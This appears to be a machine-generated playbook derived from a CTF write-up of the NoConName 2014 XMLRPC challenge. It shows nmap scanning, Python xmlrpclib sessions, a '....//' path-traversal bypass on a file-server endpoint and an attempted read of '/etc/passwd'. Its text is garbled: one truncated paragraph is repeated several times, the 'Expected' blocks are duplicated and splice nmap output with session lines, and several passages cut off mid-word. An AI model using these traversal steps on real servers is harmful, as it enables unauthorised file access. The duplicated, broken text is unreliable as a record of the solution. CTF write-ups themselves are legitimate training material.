# NoConName 2014 Finals: XMLRPC

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0C036971EF7A69FF`
> Repository: ctfs/write-ups-2014
> Original path: ncn-ctf-2014/xmlrpc/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/ncn-ctf-2014/xmlrpc/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Ncn CTF 2014
**Difficulty:** 

## Description

We get an IP address, scanning with nmap we find port 12345 open. It's an HTTP server that responds to XMLRPC requests. Using Python's xmlrpc library we get: The error message says the server requires some special kind of encoding. Looking at the HTTP headers we see only one encoding is supported (gzip) so we force our client to use it. There's only one method, get_api_endpoints. Let's call it. Since /RPC2 is the default XMLRPC path, we'll assume the other two are virtual XMLRPC server paths. Let's try them: This looks like some kind of file server, with methods to list directories, read, write and delete files. Looking good! Meh, it was a trap :D Let's try to exploit this service... While t

## Concept

We get an IP address, scanning with nmap we find port 12345 open. It's an HTTP server that responds to XMLRPC requests. Using Python's xmlrpc library we get: The error message says the server requires some special kind of encoding. Looking at the HTTP headers we see only one encoding is supported (gzip) so we force our client to use it. There's only one method, get_api_endpoints. Let's call it. Since /RPC2 is the default XMLRPC path, we'll assume the other two are virtual XMLRPC server paths. Let's try them: This looks like some kind of file server, with methods to list directories, read, write and delete files. Looking good! Meh, it was a trap :D Let's try to exploit this service... While t

## Objective

Reproduce the documented solution for NoConName 2014 Finals: XMLRPC and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

nmap, python, file, john

## Phases

### analysis: Write-up

We get an IP address, scanning with nmap we find port 12345 open. It's an HTTP server that responds to XMLRPC requests. Using Python's xmlrpc library we get: The error message says the server requires some special kind of encoding. Looking at the HTTP headers we see only one encoding is supported (gzip) so we force our client to use it. There's only one method, get_api_endpoints. Let's call it. Since /RPC2 is the default XMLRPC path, we'll assume the other two are virtual XMLRPC server paths. Le

```bash
python
Python 2.7.3 (default, Mar 13 2014, 11:03:55)
[GCC 4.7.2] on linux2
Type "help", "copyright", "credits" or "license" for more information.
>>> from xmlrpclib import *
>>> s = ServerProxy("http://target:12345", allow_none=True)
>>> s.system.listMethods()
Traceback (most recent call last):
  File "", line 1, in 
  File "/usr/lib/python2.7/xmlrpclib.py", line 1224, in __call__
    return self.__send(self.__name, args)
  File "/usr/lib/python2.7/xmlrpclib.py", line 1578, in __request
    verbose=self.__verbose
  File "/usr/lib/python2.7/xmlrpclib.py", line 1264, in request
    return self.single_request(host, handler, request_body, verbose)
  File "/usr/lib/python2.7/xmlrpclib.py", line 1312, in single_request
    response.msg,
xmlrpclib.ProtocolError:
```

**Expected:** PORT      STATE SERVICE VERSION
12345/tcp open  http    BaseHTTP 0.3 (Python SimpleXMLRPCServer; Python 2.7.3)
|_http-title: Error response
|_http-methods: No Allow or Public header in OPTIONS response (status code 501)
...
>>> t = Transport()
>>> t.encode_threshold = 0
>>> s = ServerProxy("http://target:12345", transport=t, allow_none=True)
>>> s.system.listMethods()
['get_api_endpoints', 'system.listMethods', 'system.methodHelp', 'system.methodSignature']
...
>>> s.get_api_endpoints()
['/RPC2', '/random', '/fileserver']
...
>>> s = ServerProxy("http://target:12345/fileserver", transport=t, allow_none=True)
>>> s.system.listMethods()
['append', 'delete', 'listdir', 'read', 'system.listMethods', 'system.methodHelp', 'system.methodSignature']
...
>>> s.listdir()
['flag.txt']
...
>>> s.listdir('../')
['flag.txt']
>>> s.listdir('../../../../')
['flag.txt']
...
>>> s.listdir('....//')
['fileserver', 'supervise', 'server.py', 'run']
...
>>> s = ServerProxy("http://target:12345/random", transport=t, allow_none=True)
>>> s.system.listMethods()
['getstate', 'random', 'seed', 'setstate', 'system.listMethods', 'system.methodHelp', 'system.methodSignature']
...
>>> s = ServerProxy("http://tar

### analysis: Write-up (command 2)

We get an IP address, scanning with nmap we find port 12345 open. It's an HTTP server that responds to XMLRPC requests. Using Python's xmlrpc library we get: The error message says the server requires some special kind of encoding. Looking at the HTTP headers we see only one encoding is supported (gzip) so we force our client to use it. There's only one method, get_api_endpoints. Let's call it. Since /RPC2 is the default XMLRPC path, we'll assume the other two are virtual XMLRPC server paths. Le

Documented artifact:
>>> print s.read('flag.txt')
Jack Sparrow: How did you get here?
Will Turner: Sea turtles, mate. A pair of them strapped to my feet.
Jack Sparrow: Not so easy, is it?

**Expected:** PORT      STATE SERVICE VERSION
12345/tcp open  http    BaseHTTP 0.3 (Python SimpleXMLRPCServer; Python 2.7.3)
|_http-title: Error response
|_http-methods: No Allow or Public header in OPTIONS response (status code 501)
...
>>> t = Transport()
>>> t.encode_threshold = 0
>>> s = ServerProxy("http://target:12345", transport=t, allow_none=True)
>>> s.system.listMethods()
['get_api_endpoints', 'system.listMethods', 'system.methodHelp', 'system.methodSignature']
...
>>> s.get_api_endpoints()
['/RPC2', '/random', '/fileserver']
...
>>> s = ServerProxy("http://target:12345/fileserver", transport=t, allow_none=True)
>>> s.system.listMethods()
['append', 'delete', 'listdir', 'read', 'system.listMethods', 'system.methodHelp', 'system.methodSignature']
...
>>> s.listdir()
['flag.txt']
...
>>> s.listdir('../')
['flag.txt']
>>> s.listdir('../../../../')
['flag.txt']
...
>>> s.listdir('....//')
['fileserver', 'supervise', 'server.py', 'run']
...
>>> s = ServerProxy("http://target:12345/random", transport=t, allow_none=True)
>>> s.system.listMethods()
['getstate', 'random', 'seed', 'setstate', 'system.listMethods', 'system.methodHelp', 'system.methodSignature']
...
>>> s = ServerProxy("http://tar

### analysis: Write-up (command 3)

We get an IP address, scanning with nmap we find port 12345 open. It's an HTTP server that responds to XMLRPC requests. Using Python's xmlrpc library we get: The error message says the server requires some special kind of encoding. Looking at the HTTP headers we see only one encoding is supported (gzip) so we force our client to use it. There's only one method, get_api_endpoints. Let's call it. Since /RPC2 is the default XMLRPC path, we'll assume the other two are virtual XMLRPC server paths. Le

Documented artifact:
>>> s.read('/etc/passwd')
Traceback (most recent call last):
  File "", line 1, in 
  File "/usr/lib/python2.7/xmlrpclib.py", line 1224, in __call__
    return self.__send(self.__name, args)
  File "/usr/lib/python2.7/xmlrpclib.py", line 1578, in __request
    verbose=self.__verbose
  File "/usr/lib/python2.7/xmlrpclib.py", line 1264, in request
    return self.single_request(host, handler, request_body, verbose)
  File "/usr/lib/python2.7/xmlrpclib.py", line 1297, in single_request
    return self.parse_response(response)
  File "/usr/lib/python2.7/xmlrpclib.py", line 1473, in parse_response
    return u.close()
  File "/usr/lib/python2.7/xmlrpclib.py", line 793, in close
    raise Fault(**self._stack[0])
xmlrpclib.Fault: :Hacking attempt detected! Your IP address has been traced, an FBI team will soon arrive to your location. Please stay where you are and wait for your arrest.">

**Expected:** PORT      STATE SERVICE VERSION
12345/tcp open  http    BaseHTTP 0.3 (Python SimpleXMLRPCServer; Python 2.7.3)
|_http-title: Error response
|_http-methods: No Allow or Public header in OPTIONS response (status code 501)
...
>>> t = Transport()
>>> t.encode_threshold = 0
>>> s = ServerProxy("http://target:12345", transport=t, allow_none=True)
>>> s.system.listMethods()
['get_api_endpoints', 'system.listMethods', 'system.methodHelp', 'system.methodSignature']
...
>>> s.get_api_endpoints()
['/RPC2', '/random', '/fileserver']
...
>>> s = ServerProxy("http://target:12345/fileserver", transport=t, allow_none=True)
>>> s.system.listMethods()
['append', 'delete', 'listdir', 'read', 'system.listMethods', 'system.methodHelp', 'system.methodSignature']
...
>>> s.listdir()
['flag.txt']
...
>>> s.listdir('../')
['flag.txt']
>>> s.listdir('../../../../')
['flag.txt']
...
>>> s.listdir('....//')
['fileserver', 'supervise', 'server.py', 'run']
...
>>> s = ServerProxy("http://target:12345/random", transport=t, allow_none=True)
>>> s.system.listMethods()
['getstate', 'random', 'seed', 'setstate', 'system.listMethods', 'system.methodHelp', 'system.methodSignature']
...
>>> s = ServerProxy("http://tar

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `ncn-ctf-2014/xmlrpc/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/ncn-ctf-2014/xmlrpc/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
